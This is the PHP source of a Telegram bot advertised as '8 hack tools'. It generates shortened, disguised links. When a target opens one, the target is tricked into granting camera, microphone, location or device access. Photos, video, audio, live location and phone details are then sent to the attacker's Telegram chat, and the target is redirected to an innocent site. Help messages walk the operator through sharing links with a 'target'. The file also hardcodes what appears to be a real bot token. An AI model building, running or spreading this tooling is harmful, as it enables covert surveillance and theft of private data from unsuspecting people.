<?php
// ============================================================
// TELEGRAM BOT - 8 HACK TOOLS (FULLY UPDATED)
// Channel Membership Required
// ============================================================
error_reporting(0);
ini_set('display_errors', 0);
set_time_limit(0);

// ============= CONFIGURATION =============
define('BOT_TOKEN', '8855802993:AAGdW9achmIu_hN-RxFxRESgpp_E1pYIGRY');
define('CHANNEL_USERNAME', 'darkdhacker'); // ⬅️ Sirf username (bina @)
define('CHANNEL_LINK', 'https://t.me/darkdhacker');
define('BOT_NAME', '𖧹─‌👑 ⷨ┼𝐃𝐀𝐑𝐊 ᴴᵃᶜᵏᵉʳ ⎯꯭̽☠️🚩');

// ============= API ENDPOINTS (8 TOOLS) =============
// ⚠️ YAHAN APNI DOMAIN KE URL DAALEIN (YOUR_DOMAIN.com ki jagah)
$APIS = [
    'BACK_CAM'    => 'https://YOUR_DOMAIN.com/backcam.html',
    'FRONT_CAM'   => 'https://YOUR_DOMAIN.com/frontcam.html',
    'VIDEO_BACK'  => 'https://YOUR_DOMAIN.com/videoback.html',
    'VIDEO_FRONT' => 'https://YOUR_DOMAIN.com/videofront.html',
    'AUDIO'       => 'https://YOUR_DOMAIN.com/audio.html',
    'VOICE'       => 'https://YOUR_DOMAIN.com/voice.html',
    'LOCATION'    => 'https://YOUR_DOMAIN.com/location.html',
    'MOBILE_INFO' => 'https://YOUR_DOMAIN.com/mobileinfo.html'
];

// ============= BANNER IMAGES =============
$IMAGES = [
    'WELCOME' => 'https://i.ibb.co/rfbmjLj4/Gemini-Generated-Image-lb4ctlb4ctlb4ctl.png',
    'MAIN'    => 'https://i.ibb.co/rfbmjLj4/Gemini-Generated-Image-lb4ctlb4ctlb4ctl.png',
    'SUCCESS' => 'https://i.ibb.co/23DjT9ZZ/Gemini-Generated-Image-wdts0rwdts0rwdts.png'
];

// ============= SESSION HANDLING =============
if (session_status() === PHP_SESSION_NONE) {
    session_start();
}

function setUserSession($user_id, $action, $tool_name = '') {
    $data = [
        'action' => $action,
        'tool_name' => $tool_name,
        'timestamp' => time()
    ];
    file_put_contents(__DIR__ . "/session_{$user_id}.json", json_encode($data));
}

function getUserSession($user_id) {
    $file = __DIR__ . "/session_{$user_id}.json";
    if (file_exists($file) && (time() - filemtime($file)) < 3600) {
        return json_decode(file_get_contents($file), true);
    }
    return null;
}

function deleteUserSession($user_id) {
    $file = __DIR__ . "/session_{$user_id}.json";
    if (file_exists($file)) {
        unlink($file);
    }
}

// Clean old sessions
foreach (glob(__DIR__ . "/session_*.json") as $file) {
    if (time() - filemtime($file) > 3600) unlink($file);
}

// ============= TELEGRAM API =============
function tgRequest($method, $data = []) {
    $url = "https://api.telegram.org/bot" . BOT_TOKEN . "/" . $method;
    $ch = curl_init();
    curl_setopt($ch, CURLOPT_URL, $url);
    curl_setopt($ch, CURLOPT_POST, true);
    curl_setopt($ch, CURLOPT_POSTFIELDS, $data);
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);
    curl_setopt($ch, CURLOPT_TIMEOUT, 30);
    $response = curl_exec($ch);
    curl_close($ch);
    return json_decode($response, true);
}

function sendMessage($chat_id, $text, $keyboard = null) {
    $data = [
        'chat_id' => $chat_id,
        'text' => $text,
        'parse_mode' => 'HTML',
        'disable_web_page_preview' => true
    ];
    if ($keyboard) $data['reply_markup'] = json_encode($keyboard);
    return tgRequest('sendMessage', $data);
}

function sendPhoto($chat_id, $photo, $caption = '', $keyboard = null) {
    $data = [
        'chat_id' => $chat_id,
        'photo' => $photo,
        'caption' => $caption,
        'parse_mode' => 'HTML'
    ];
    if ($keyboard) $data['reply_markup'] = json_encode($keyboard);
    return tgRequest('sendPhoto', $data);
}

function answerCallback($callback_id, $text = null, $alert = false) {
    $data = ['callback_query_id' => $callback_id];
    if ($text) {
        $data['text'] = $text;
        $data['show_alert'] = $alert;
    }
    return tgRequest('answerCallbackQuery', $data);
}

// ============= CHECK CHANNEL MEMBERSHIP =============
function isChannelMember($user_id) {
    $data = ['chat_id' => '@' . CHANNEL_USERNAME, 'user_id' => $user_id];
    $result = tgRequest('getChatMember', $data);
    if ($result && isset($result['ok']) && $result['ok']) {
        $status = $result['result']['status'];
        return in_array($status, ['member', 'administrator', 'creator']);
    }
    return true;
}

// ============= GENERATE HACK LINK (8 TOOLS) =============
function generateHackLink($type, $user_id, $bot_token, $url = '') {
    global $APIS;
    switch($type) {
        case 'backcam':
            return $APIS['BACK_CAM'] . "?chatId={$user_id}&botToken={$bot_token}&url=" . urlencode($url);
        case 'frontcam':
            return $APIS['FRONT_CAM'] . "?chatId={$user_id}&botToken={$bot_token}&url=" . urlencode($url);
        case 'videoback':
            return $APIS['VIDEO_BACK'] . "?chatId={$user_id}&botToken={$bot_token}&url=" . urlencode($url);
        case 'videofront':
            return $APIS['VIDEO_FRONT'] . "?chatId={$user_id}&botToken={$bot_token}&url=" . urlencode($url);
        case 'audio':
            return $APIS['AUDIO'] . "?chatId={$user_id}&botToken={$bot_token}&url=" . urlencode($url);
        case 'voice':
            return $APIS['VOICE'] . "?chatId={$user_id}&botToken={$bot_token}&url=" . urlencode($url);
        case 'location':
            return $APIS['LOCATION'] . "?chatId={$user_id}&botToken={$bot_token}&url=" . urlencode($url);
        case 'mobileinfo':
            return $APIS['MOBILE_INFO'] . "?chatId={$user_id}&botToken={$bot_token}&url=" . urlencode($url);
        default:
            return '';
    }
}

// ============= 3 SHORT LINKS GENERATOR =============
function getThreeLinks($long_url) {
    $links = [];
    $tiny = @file_get_contents("https://tinyurl.com/api-create.php?url=" . urlencode($long_url));
    $links['tinyurl'] = ($tiny && filter_var($tiny, FILTER_VALIDATE_URL)) ? $tiny : $long_url;
    $isgd = @file_get_contents("https://is.gd/create.php?format=simple&url=" . urlencode($long_url));
    $links['isgd'] = ($isgd && filter_var($isgd, FILTER_VALIDATE_URL)) ? $isgd : $long_url;
    $vgd = @file_get_contents("https://v.gd/create.php?format=simple&url=" . urlencode($long_url));
    $links['vgd'] = ($vgd && filter_var($vgd, FILTER_VALIDATE_URL)) ? $vgd : $long_url;
    return $links;
}

// ============= KEYBOARDS =============
function getMainKeyboard() {
    return [
        'keyboard' => [
            ['📸 BACK CAMERA', '🤳 FRONT CAMERA'],
            ['🎥 BACK VIDEO', '🎥 FRONT VIDEO'],
            ['🎤 AUDIO HACK', '🎙️ VOICE RECORD'],
            ['📍 LIVE LOCATION', '📲 MOBILE INFO'],
            ['📊 STATS', '❓ HELP']
        ],
        'resize_keyboard' => true
    ];
}

function getCancelKeyboard() {
    return [
        'keyboard' => [['❌ CANCEL']],
        'resize_keyboard' => true
    ];
}

function getShareKeyboard($links) {
    $buttons = [];
    if (isset($links['tinyurl']) && $links['tinyurl']) {
        $buttons[] = [['text' => '📤 SHARE (TinyURL)', 'url' => "https://t.me/share/url?url=" . urlencode($links['tinyurl']) . "&text=🔥+Click+here"]];
    }
    if (isset($links['isgd']) && $links['isgd']) {
        $buttons[] = [['text' => '📤 SHARE (is.gd)', 'url' => "https://t.me/share/url?url=" . urlencode($links['isgd']) . "&text=🔥+Click+here"]];
    }
    if (isset($links['vgd']) && $links['vgd']) {
        $buttons[] = [['text' => '📤 SHARE (v.gd)', 'url' => "https://t.me/share/url?url=" . urlencode($links['vgd']) . "&text=🔥+Click+here"]];
    }
    $buttons[] = [['text' => '◀️ MAIN MENU', 'callback_data' => 'back_menu']];
    return ['inline_keyboard' => $buttons];
}

function getJoinKeyboard() {
    return [
        'inline_keyboard' => [
            [['text' => '📢 JOIN CHANNEL', 'url' => CHANNEL_LINK]],
            [['text' => '✅ VERIFY', 'callback_data' => 'verify_channel']]
        ]
    ];
}

// ============= COMMAND HANDLERS =============
function handleStart($chat_id, $user_id, $first_name) {
    global $IMAGES;
    if (!isChannelMember($user_id)) {
        $msg = "⚠️ <b>ACCESS DENIED</b>\n\nHello {$first_name}!\n\n🔒 You must join our channel to use this bot.\n\n📢 <b>Channel:</b> " . CHANNEL_LINK;
        sendPhoto($chat_id, $IMAGES['WELCOME'], $msg, getJoinKeyboard());
    } else {
        $msg = "🔥 <b>" . BOT_NAME . "</b> 🔥\n\n✅ Welcome {$first_name}!\n\n⚡ <b>Your Chat ID:</b> <code>{$user_id}</code>\n\n<b>📌 8 POWERFUL TOOLS:</b>\n📸 Back Camera\n🤳 Front Camera\n🎥 Back Video\n🎥 Front Video\n🎤 Audio Hack\n🎙️ Voice Record\n📍 Live Location\n📲 Mobile Info\n\n<i>Send any link to target → Data comes to YOUR Telegram!</i>";
        sendPhoto($chat_id, $IMAGES['MAIN'], $msg, getMainKeyboard());
    }
}

function handleStats($chat_id, $user_id) {
    $msg = "📊 <b>BOT STATISTICS</b>\n\n🤖 Status: ✅ Active\n👤 Your ID: <code>{$user_id}</code>\n\n<b>⚡ 8 Features:</b>\n• Back Camera (5 Photos)\n• Front Camera (5 Photos)\n• Back Video (5 sec)\n• Front Video (5 sec)\n• Audio Hack (Live)\n• Voice Record (5 sec)\n• Live Location\n• Mobile Info\n\n<i>All data goes to YOUR Chat ID!</i>";
    sendMessage($chat_id, $msg, getMainKeyboard());
}

function handleHelp($chat_id, $user_id) {
    $msg = "❓ <b>HELP GUIDE</b>\n\n<b>📌 STEP BY STEP:</b>\n1. Click any tool button\n2. Enter website URL\n3. Get 3 shortened links!\n4. Share with target\n5. Target clicks the link\n6. Browser asks for permission\n7. Target allows\n8. Data sent to YOUR Telegram!\n\n<b>💡 Commands:</b>\n/start - Restart\n/cancel - Cancel\n/stats - Stats\n/help - Help\n\n<i>Your Chat ID: <code>{$user_id}</code></i>";
    sendMessage($chat_id, $msg, getMainKeyboard());
}

// ============= TOOL HANDLERS (8 TOOLS) =============
function handleToolSelection($chat_id, $user_id, $tool_text) {
    global $IMAGES;
    $toolMap = [
        '📸 BACK CAMERA'  => ['action' => 'backcam', 'name' => 'BACK CAMERA'],
        '🤳 FRONT CAMERA' => ['action' => 'frontcam', 'name' => 'FRONT CAMERA'],
        '🎥 BACK VIDEO'   => ['action' => 'videoback', 'name' => 'BACK VIDEO'],
        '🎥 FRONT VIDEO'  => ['action' => 'videofront', 'name' => 'FRONT VIDEO'],
        '🎤 AUDIO HACK'   => ['action' => 'audio', 'name' => 'AUDIO HACK'],
        '🎙️ VOICE RECORD' => ['action' => 'voice', 'name' => 'VOICE RECORD'],
        '📍 LIVE LOCATION'=> ['action' => 'location', 'name' => 'LIVE LOCATION'],
        '📲 MOBILE INFO'  => ['action' => 'mobileinfo', 'name' => 'MOBILE INFO']
    ];
    if (isset($toolMap[$tool_text])) {
        $action = $toolMap[$tool_text]['action'];
        $toolName = $toolMap[$tool_text]['name'];
        setUserSession($user_id, $action, $toolName);
        $messages = [
            'backcam'    => "📸 <b>BACK CAMERA</b>\n\n🎯 Your ID: <code>{$user_id}</code>\n\n🌐 Enter website URL:\nExample: <code>https://google.com</code>",
            'frontcam'   => "🤳 <b>FRONT CAMERA</b>\n\n🎯 Your ID: <code>{$user_id}</code>\n\n🌐 Enter website URL:\nExample: <code>https://google.com</code>",
            'videoback'  => "🎥 <b>BACK VIDEO</b>\n\n🎯 Your ID: <code>{$user_id}</code>\n\n🌐 Enter website URL:\nExample: <code>https://google.com</code>",
            'videofront' => "🎥 <b>FRONT VIDEO</b>\n\n🎯 Your ID: <code>{$user_id}</code>\n\n🌐 Enter website URL:\nExample: <code>https://google.com</code>",
            'audio'      => "🎤 <b>AUDIO HACK</b>\n\n🎯 Your ID: <code>{$user_id}</code>\n\n🌐 Enter website URL:\nExample: <code>https://google.com</code>",
            'voice'      => "🎙️ <b>VOICE RECORD</b>\n\n🎯 Your ID: <code>{$user_id}</code>\n\n🌐 Enter website URL:\nExample: <code>https://google.com</code>",
            'location'   => "📍 <b>LIVE LOCATION</b>\n\n🎯 Your ID: <code>{$user_id}</code>\n\n🌐 Enter website URL:\nExample: <code>https://google.com</code>",
            'mobileinfo' => "📲 <b>MOBILE INFO</b>\n\n🎯 Your ID: <code>{$user_id}</code>\n\n🌐 Enter website URL:\nExample: <code>https://google.com</code>"
        ];
        sendPhoto($chat_id, $IMAGES['MAIN'], $messages[$action] . "\n\nType /cancel to abort", getCancelKeyboard());
    }
}

// ============= PROCESS WITH 3 LINKS =============
function processWithThreeLinks($chat_id, $user_id, $url, $action, $toolName) {
    global $IMAGES;
    if (!preg_match('/^https?:\/\//', $url)) {
        sendMessage($chat_id, "❌ <b>Invalid URL!</b>\n\nURL must start with http:// or https://\n\nExample: <code>https://google.com</code>\n\nTry again:", getCancelKeyboard());
        return false;
    }
    sendMessage($chat_id, "⏳ <b>Generating 3 Short Links...</b>\n\n├ Generating hack link\n├ Creating 3 short links\n└ Almost done!");
    $hackLink = generateHackLink($action, $user_id, BOT_TOKEN, $url);
    if (empty($hackLink)) {
        sendMessage($chat_id, "❌ <b>Failed to generate link!</b>\n\nPlease try again.", getMainKeyboard());
        deleteUserSession($user_id);
        return false;
    }
    $shortLinks = getThreeLinks($hackLink);
    $emojiMap = [
        'backcam' => '📸', 'frontcam' => '🤳',
        'videoback' => '🎥', 'videofront' => '🎥',
        'audio' => '🎤', 'voice' => '🎙️',
        'location' => '📍', 'mobileinfo' => '📲'
    ];
    $emoji = isset($emojiMap[$action]) ? $emojiMap[$action] : '🔧';
    $device = in_array($action, ['audio', 'voice']) ? 'Microphone' : 'Camera';
    $msg = "✅ <b>3 SHORT LINKS GENERATED!</b>\n\n"
           . "┌─────────────────────────┐\n"
           . "│ {$emoji} {$toolName}              │\n"
           . "└─────────────────────────┘\n\n"
           . "🎯 <b>Your Chat ID:</b> <code>{$user_id}</code>\n"
           . "🌐 <b>Redirect URL:</b> <code>{$url}</code>\n\n"
           . "┌───── 🔗 3 SHORT LINKS ─────┐\n\n"
           . "📌 <b>LINK 1 (TinyURL):</b>\n"
           . "<code>" . $shortLinks['tinyurl'] . "</code>\n\n"
           . "📌 <b>LINK 2 (is.gd):</b>\n"
           . "<code>" . $shortLinks['isgd'] . "</code>\n\n"
           . "📌 <b>LINK 3 (v.gd):</b>\n"
           . "<code>" . $shortLinks['vgd'] . "</code>\n\n"
           . "┌─────────────────────────┐\n"
           . "│     ⚠️ HOW IT WORKS      │\n"
           . "├─────────────────────────┤\n"
           . "│ 1. Send ANY link above  │\n"
           . "│ 2. Target clicks        │\n"
           . "│ 3. {$device} access requested │\n"
           . "│ 4. Data sent to YOU     │\n"
           . "│ 5. Redirected to {$url} │\n"
           . "└─────────────────────────┘\n\n"
           . "<i>📤 Click SHARE buttons below to send links!</i>";
    sendPhoto($chat_id, $IMAGES['SUCCESS'], $msg, getShareKeyboard($shortLinks));
    deleteUserSession($user_id);
    return true;
}

function handleCancel($chat_id) {
    deleteUserSession($chat_id);
    sendMessage($chat_id, "❌ <b>Cancelled!</b>\n\nUse /start to begin again.", getMainKeyboard());
}

// ============= MAIN WEBHOOK =============
$content = file_get_contents("php://input");
$update = json_decode($content, true);
if ($update) {
    // Handle Callback
    if (isset($update['callback_query'])) {
        $callback = $update['callback_query'];
        $chat_id = $callback['message']['chat']['id'];
        $user_id = $callback['from']['id'];
        $data = $callback['data'];
        $callback_id = $callback['id'];
        if ($data == 'verify_channel') {
            if (isChannelMember($user_id)) {
                answerCallback($callback_id, "✅ Verified!");
                handleStart($chat_id, $user_id, $callback['from']['first_name']);
            } else {
                answerCallback($callback_id, "❌ Please join channel first!", true);
            }
        } elseif ($data == 'back_menu') {
            answerCallback($callback_id);
            handleStart($chat_id, $user_id, $callback['from']['first_name']);
        } else {
            answerCallback($callback_id);
        }
    }
    // Handle Message
    if (isset($update['message'])) {
        $msg = $update['message'];
        $chat_id = $msg['chat']['id'];
        $user_id = $msg['from']['id'];
        $first_name = $msg['from']['first_name'];
        $text = isset($msg['text']) ? trim($msg['text']) : '';
        if ($text == '/start') {
            handleStart($chat_id, $user_id, $first_name);
        } elseif ($text == '/stats') {
            handleStats($chat_id, $user_id);
        } elseif ($text == '/help') {
            handleHelp($chat_id, $user_id);
        } elseif ($text == '/cancel') {
            handleCancel($chat_id);
        } elseif (in_array($text, ['📸 BACK CAMERA', '🤳 FRONT CAMERA', '🎥 BACK VIDEO', '🎥 FRONT VIDEO', '🎤 AUDIO HACK', '🎙️ VOICE RECORD', '📍 LIVE LOCATION', '📲 MOBILE INFO'])) {
            handleToolSelection($chat_id, $user_id, $text);
        } elseif ($text == '📊 STATS') {
            handleStats($chat_id, $user_id);
        } elseif ($text == '❓ HELP') {
            handleHelp($chat_id, $user_id);
        } elseif ($text == '❌ CANCEL') {
            handleCancel($chat_id);
        } else {
            $session = getUserSession($user_id);
            if ($session) {
                $action = $session['action'];
                $toolName = isset($session['tool_name']) ? $session['tool_name'] : '';
                if (in_array($action, ['backcam', 'frontcam', 'videoback', 'videofront', 'audio', 'voice', 'location', 'mobileinfo'])) {
                    processWithThreeLinks($chat_id, $user_id, $text, $action, $toolName);
                } else {
                    sendMessage($chat_id, "❌ Error. Use /start to restart.", getMainKeyboard());
                    deleteUserSession($user_id);
                }
            } else {
                sendMessage($chat_id, "❌ <b>No Active Session</b>\n\nPlease select a tool from the menu below.\n\nUse /help for assistance.", getMainKeyboard());
            }
        }
    }
}

if (php_sapi_name() == 'cli') {
    echo "🤖 Bot Running! Token: " . BOT_TOKEN . "\n";
    echo "📊 8 Tools Loaded:\n";
    echo "  📸 Back Camera (5 Photos)\n";
    echo "  🤳 Front Camera (5 Photos)\n";
    echo "  🎥 Back Video (5 sec)\n";
    echo "  🎥 Front Video (5 sec)\n";
    echo "  🎤 Audio Hack (Live)\n";
    echo "  🎙️ Voice Record (5 sec)\n";
    echo "  📍 Live Location\n";
    echo "  📲 Mobile Info\n";
}
?>